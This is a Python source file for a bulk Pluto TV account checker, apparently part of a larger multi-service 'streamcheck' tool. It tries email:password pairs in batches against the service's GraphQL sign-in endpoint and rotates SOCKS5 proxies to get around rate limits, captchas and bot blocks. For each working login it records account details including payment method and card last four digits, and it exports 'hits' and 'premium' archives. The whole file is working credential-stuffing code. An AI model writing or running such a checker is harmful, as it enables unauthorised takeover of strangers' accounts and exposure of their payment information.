"""Pluto TV checker (requests-only, no browser).

Pluto TV is Paramount's free ad-supported service; accounts are
free (watchlist/profiles), there is no paid Premium tier.
Route (Terra Nova, same identity stack as Paramount+):
  POST pluto.tv/api/tn/signup/graphql/ signIn {email,password}
Dummy live 2026-12-16: success=false message=invalid_credentials
(real verdict, no captcha). Capture: app-shell userContext
(cbsPackageInfo/profiles/country) + fetch-subscription-data.
Premium ONLY if an explicit paid package appears (not
NEW_FREE_PACKAGE/FREE/empty); a normal Pluto account = Free
explicit, never stocked as premium. Problem/2FA excluded.
Tokens/cookies never stored in capture.
"""
from __future__ import annotations
import os, re, threading, time
import streamcheck as sc

SERVICE = "Pluto TV"; EMOJI = "🪐"; CMD = "plutotv"; TV_CMD = "plutotv"
BULK_CAP = 500; BULK_CONCURRENCY = 8; BULK_DELAY_S = 0; GATE_START = 4
STOP_VERDICTS = sc.STOP_VERDICTS
MAX_ACCOUNTS_PER_CODE = sc.MAX_ACCOUNTS_PER_CODE
HOST = os.environ.get("PLUTOTV_HOST", "https://pluto.tv")
SESSION_COOKIE_NAMES = ()
parse_plutotv_accounts_detailed = sc.parse_accounts_detailed
decode_qr_image = sc.decode_qr_image
_account_strength = sc.account_strength

def parse_plutotv_cookies(data, filename=""): return []
def extract_plutotv_code(text): return None

def _proxies():
    env = os.environ.get("PLUTOTV_PROXIES", "").strip()
    if env: return [p.strip() for p in env.split(",") if p.strip()]
    return [None] + ["socks5h://127.0.0.1:%d" % p for p in (18081,18082,18084,18085)]
_ROT = {"idx": 0, "bad_until": {}}; _LOCK = threading.Lock()
def _next_proxy(bad=None):
    pool = _proxies(); now = time.time()
    with _LOCK:
        if bad: _ROT["bad_until"][bad] = now + 120
        for step in range(len(pool)):
            cand = pool[(_ROT["idx"]+step) % len(pool)]
            if _ROT["bad_until"].get(cand, 0) <= now:
                _ROT["idx"] = (_ROT["idx"]+step+1) % len(pool); return cand
        cand = pool[_ROT["idx"] % len(pool)]; _ROT["idx"] += 1; return cand

def _session(proxy=None):
    return sc.make_session(HOST, HOST+"/us/account/sign-in/", proxy=proxy)
def _fail(verdict, detail, email=None):
    return {"alive": False, "verdict": verdict, "detail": detail, "email": email,
            "capture": {"email_masked": sc.mask_email(email), "checked_at": sc.checked_at()}, "token": None}

_SENSITIVE = {"accesstoken","refreshtoken","access_token","refresh_token","token","password","email","mail","phone","address","ip","session","cookie"}
def _flatten(obj, prefix="", out=None, depth=0):
    out = {} if out is None else out
    if depth > 6: return out
    if isinstance(obj, dict):
        for k, v in obj.items():
            if str(k).lower() in _SENSITIVE: continue
            path = "%s.%s" % (prefix, k) if prefix else str(k)
            if isinstance(v, dict):
                if v: _flatten(v, path, out, depth+1)
            elif isinstance(v, list):
                if v and all(not isinstance(x,(dict,list)) for x in v):
                    out[path] = ", ".join(str(x)[:40] for x in v[:6])
                elif v:
                    out[path+" (count)"] = len(v)
                    for x in v[:3]: _flatten(x, path, out, depth+1)
            elif v not in (None, ""):
                text = v if isinstance(v,(bool,int,float)) else str(v)[:90]
                if isinstance(text,str) and "@" in text: continue
                out[path] = text
    elif isinstance(obj, list):
        for x in obj[:3]: _flatten(x, prefix, out, depth+1)
    return out
def _extra(*bodies):
    extra = {}
    for b in bodies:
        if isinstance(b,(dict,list)):
            for p,v in _flatten(b).items(): extra.setdefault(p,v)
    return dict(list(extra.items())[:80])

_SIGNIN = ("mutation SignIn($formFields: SignInFormFields!) { "
           "signIn(formFields:$formFields) { userId success message maxLoginAttempts } }")
_USERCTX = ("query UserContext { userFullProfile { "
            "activeProfile { profileType locale } entitlement { multiPackageTracking } "
            "cbsPackageInfo { packageSource packageStatus billingCadence planType "
            "productName packageCode vendorCode } accountProfiles { profileType } "
            "userStatus { description } userRegistrationCountry isLoggedIn optIn } }")

def _gql(s, path, query, variables, source):
    return s.post(HOST+path, json={"query": query, "variables": variables}, timeout=15,
                  headers={"Content-Type": "application/json", "apollo-require-preflight": "true",
                           "request-source": source, "Origin": HOST,
                           "Referer": HOST+"/us/account/sign-in/"})

def build_capture(email, profile=None, sub=None, user_id=None, live_check=""):
    profile = profile or {}; sub = sub or {}
    pkgs = profile.get("cbsPackageInfo") or []
    pkg = pkgs[0] if pkgs and isinstance(pkgs[0], dict) else {}
    code = str(pkg.get("packageCode") or sc.deep(sub, ("packageCode","planId","productCode")) or "")
    plan_name = sc.scalar(pkg.get("productName")) or sc.scalar(sc.deep(sub, ("plan","planName","productName")))
    status_raw = sc.scalar(pkg.get("packageStatus")) or sc.scalar(sc.deep(sub, ("status","subscriptionStatus")))
    expiry = sc.fmt_date(sc.deep(sub, ("expiry","expiryDate","endDate","nextBillingDate","renewalDate")))
    if expiry and not re.match(r"\d{4}-\d{2}-\d{2}", str(expiry)): expiry = None
    days = sc.days_left(expiry)
    blob = (code+" "+str(plan_name or "")+" "+str(status_raw or "")).lower()
    problem = bool(any(w in blob for w in ("banned","suspended","disabled","locked","terminated"))) or None
    on_hold = bool(any(w in blob for w in ("on_hold","hold","grace","past_due","paused"))) or None
    expired = bool(days is not None and days < 0) or "expired" in blob or "churn" in blob
    free_code = (not code) or code.upper() in ("NEW_FREE_PACKAGE","FREE","FREE_PACKAGE","PLUTO_FREE") \
        or "free" in blob
    if not free_code and not expired and not on_hold and not problem:
        is_premium, plan_active, plan_unknown, status = True, True, False, "Active"
        plan = plan_name or "Pluto TV Premium"
    elif not free_code and expired:
        is_premium, plan_active, plan_unknown, status = False, False, False, "Expired"
        plan = plan_name or code
    else:
        # Pluto TV accounts are free by design.
        is_premium, plan_active, plan_unknown, status = False, False, False, "Free"
        plan = "Free (ad-supported)"; expiry = days = None
    if on_hold and is_premium is True:
        is_premium, plan_active, status = False, False, "On Hold"
    profiles = profile.get("accountProfiles") or []
    active = profile.get("activeProfile") or {}
    auto_renew = sc.deep(sub, ("autoRenew","auto_renew","renew"))
    price = sc.deep(sub, ("price","amount"))
    currency = sc.deep(sub, ("currency","currencyCode"))
    payment = sc.deep(sub, ("paymentMethod","provider","vendorCode","store")) or pkg.get("vendorCode")
    brand = sc.deep(sub, ("cardBrand","brand"))
    last4 = sc.deep(sub, ("last4","cardLast4","lastDigits"))
    if last4 is not None:
        d = re.sub(r"\D","",str(last4)); last4 = d[-4:] if len(d) >= 4 else None
    member_since = sc.fmt_date(sc.deep(sub, ("memberSince","createdAt","registrationDate")))
    if member_since and not re.match(r"\d{4}-\d{2}-\d{2}", str(member_since)): member_since = None
    cap = {
        "membership": ("Premium" if is_premium is True and plan_active else "On-Hold" if on_hold else
                       "Expired" if status=="Expired" else "Free"),
        "plan": plan, "plan_id": code or None,
        "plan_type": sc.scalar(pkg.get("planType")), "plan_period": sc.scalar(pkg.get("billingCadence")),
        "package_source": sc.scalar(pkg.get("packageSource")), "package_status": status_raw,
        "subscription_status": status, "is_premium": is_premium, "plan_active": plan_active,
        "plan_unknown": True if plan_unknown else None,
        "expiry": expiry, "next_payment_date": expiry if is_premium else None, "days_left": days,
        "auto_renew": auto_renew if isinstance(auto_renew,bool) else sc.scalar(auto_renew),
        "on_hold": on_hold, "price": sc.scalar(price), "currency": sc.scalar(currency),
        "payment_method": sc.scalar(payment), "card_brand": sc.scalar(brand), "card_last4": sc.scalar(last4),
        "username": sc.scalar(sc.deep(sub, ("username","name","displayName"))),
        "email_masked": sc.mask_email(email),
        "email_verified": sc.deep(sub, ("emailVerified","verified")),
        "country": sc.scalar(profile.get("userRegistrationCountry") or sc.deep(sub, ("country","countryCode"))),
        "language": sc.scalar(active.get("locale")),
        "profile_type": sc.scalar(active.get("profileType")),
        "profiles_count": len(profiles) if profiles else None,
        "user_status": sc.scalar((profile.get("userStatus") or {}).get("description")),
        "opt_in": profile.get("optIn") if isinstance(profile.get("optIn"), bool) else sc.scalar(profile.get("optIn")),
        "member_since": member_since, "account_id": sc.scalar(user_id),
        "problem": problem, "extra_fields": _extra(profile, sub),
        "login_route": None, "live_check": live_check or None, "checked_at": sc.checked_at(),
    }
    return cap

def _login_once(email, password, s):
    try: s.get(HOST+"/us/account/sign-in/", timeout=12)
    except Exception: pass
    try:
        resp = _gql(s, "/api/tn/signup/graphql/", _SIGNIN,
                    {"formFields": {"email": email, "password": password}}, "signIn")
    except Exception as exc:
        return ("rotate", "network_timeout" if sc._is_timeout(exc) else "network",
                "Pluto TV login %s — password NOT proven wrong." % type(exc).__name__)
    text = resp.text or ""; body = sc.resp_json(resp); low = text.lower()
    signin = ((body.get("data") or {}).get("signIn") or {}) if isinstance(body, dict) else {}
    if resp.status_code == 429 or "too many" in low:
        return ("rotate","rate_limited","Pluto TV rate-limited — password NOT proven wrong.")
    if any(k in low for k in ("captcha","recaptcha","cf-chl")) and not signin:
        return ("rotate","captcha","Pluto TV captcha — password NOT tested.")
    if resp.status_code == 403 and not signin:
        return ("rotate","bot_blocked","Pluto TV blocked (403) — password NOT tested; rotating egress.")
    if signin and not signin.get("success"):
        msg = str(signin.get("message") or "").lower()
        if "invalid" in msg or "credential" in msg:
            return _fail("wrong_password", "Pluto TV email/password doesn't match.", email)
        if "captcha" in msg:
            return ("rotate","captcha","Pluto TV captcha — password NOT tested.")
        if "lock" in msg or "attempt" in msg:
            return ("rotate","rate_limited","Pluto TV login attempts limited.")
        return _fail("login_rejected", "Pluto TV signIn failed: %s" % signin.get("message"), email)
    if signin.get("success"):
        profile, sub = {}, {}
        try:
            r = _gql(s, "/api/tn/app-shell/graphql/", _USERCTX, {}, "userContext")
            profile = ((sc.resp_json(r).get("data") or {}).get("userFullProfile") or {})
        except Exception: pass
        try:
            r = s.get(HOST+"/account/xhr/fetch-subscription-data/", timeout=12,
                      headers={"Origin": HOST, "Referer": HOST+"/us/account/"})
            if r.status_code == 200: sub = sc.resp_json(r)
        except Exception: pass
        cap = build_capture(email, profile, sub, signin.get("userId"), live_check="login ok")
        cap["login_route"] = "plutotv mail:pass (GraphQL signIn)"
        return {"alive": True, "verdict": "alive", "detail": "Pluto TV login ok.",
                "email": email, "capture": cap, "token": None}
    if resp.status_code >= 500:
        return ("rotate","network","Pluto TV server HTTP %s — password NOT proven wrong." % resp.status_code)
    return _fail("login_rejected", "Pluto TV login rejected (HTTP %s) — password NOT proven wrong." % resp.status_code, email)

def check_plutotv_account(email, password, session=None):
    if session is not None:
        r = _login_once(email, password, session)
        return _fail(r[1], r[2], email) if isinstance(r, tuple) else r
    proxy = _next_proxy(); last = None
    for attempt in range(2):
        r = _login_once(email, password, _session(proxy=proxy))
        if not (isinstance(r, tuple) and r and r[0] == "rotate"): return r
        last = r; proxy = _next_proxy(bad=proxy)
    return _fail(last[1], last[2], email)

def check_plutotv_cookies(cookies, source_name=""):
    return _fail("session_expired", "Pluto TV cookie checking is not proven — send mail:pass instead.")
def try_plutotv_tv_login(code, accounts, session_factory=None):
    return {"ok": False, "verdict": "tv_not_proven", "detail": "Pluto TV TV code login not proven here.", "tried": 0, "account": None}

CAPTURE_ROWS = [
    ("Membership","membership"),("Plan","plan"),("PlanID","plan_id"),("Plan type","plan_type"),
    ("Plan period","plan_period"),("Package source","package_source"),("Package status","package_status"),
    ("Status","subscription_status"),("Premium","is_premium"),("Plan active","plan_active"),
    ("Expiry","expiry"),("Next payment date","next_payment_date"),("Days left","days_left"),
    ("Auto-renew","auto_renew"),("On Hold","on_hold"),("Price","price"),("Currency","currency"),
    ("Payment","payment_method"),("Card brand","card_brand"),("Card last4","card_last4"),
    ("Username","username"),("Email","email_masked"),("Email verified","email_verified"),
    ("Country","country"),("Language","language"),("Profile type","profile_type"),
    ("Profiles","profiles_count"),("User status","user_status"),("Opt-in","opt_in"),
    ("Member since","member_since"),("Extra fields","extra_fields"),("Account ID","account_id"),
    ("Login route","login_route"),("Live check","live_check"),("Checked at","checked_at"),
]
_FREE_NA = {"expiry","next_payment_date","days_left","auto_renew","on_hold","price","currency","payment_method","card_brand","card_last4"}
_GROUPS = [
    ("Plan","crown","👑",("membership","plan","plan_id","plan_type","plan_period","package_source","package_status","subscription_status","is_premium","plan_active","expiry","next_payment_date","days_left","auto_renew","on_hold","price","currency")),
    ("Payment","card","💳",("payment_method","card_brand","card_last4")),
    ("Account","user","👤",("username","email_masked","email_verified","country","language","profile_type","profiles_count","user_status","opt_in","member_since","extra_fields","account_id")),
    ("Check","key","🔑",("login_route","live_check","checked_at")),
]
def plain_capture(cap, mailpass=None): return sc.plain_capture(cap, CAPTURE_ROWS, _FREE_NA, mailpass)
def format_plutotv_card(cap, footer=None): return sc.format_card(SERVICE, EMOJI, cap, CAPTURE_ROWS, _GROUPS, _FREE_NA, footer)
def format_plutotv_failure(verdict, detail): return sc.format_failure(SERVICE, EMOJI, verdict, detail, CMD)
def format_plutotv_progress(done,total,hits=0,premium=0,free=0,failed=0,stage="checking",skipped=0,elapsed_s=None,last_hits=None,bad=None,errors=None,on_hold=0,expired=0):
    return sc.format_progress(SERVICE,EMOJI,done,total,hits,premium,free,failed,stage,skipped,elapsed_s=elapsed_s,last_hits=last_hits,bad=bad,errors=errors,on_hold=on_hold,expired=expired)
def format_plutotv_summary(results,total,meta=None,stopped=None): return sc.format_summary(SERVICE,EMOJI,CMD,results,total,meta,stopped)
def render_results_file(results,source_name="",meta=None,stopped=None,total=None):
    return sc.render_results(SERVICE,CAPTURE_ROWS,_FREE_NA,results,source_name,meta,stopped,total)
def build_hits_zip(results,source_name=""): return sc.build_zip(SERVICE,CAPTURE_ROWS,_FREE_NA,results,source_name)
def build_premium_zip(results,source_name=""): return sc.build_premium_zip(SERVICE,CAPTURE_ROWS,_FREE_NA,results,source_name)
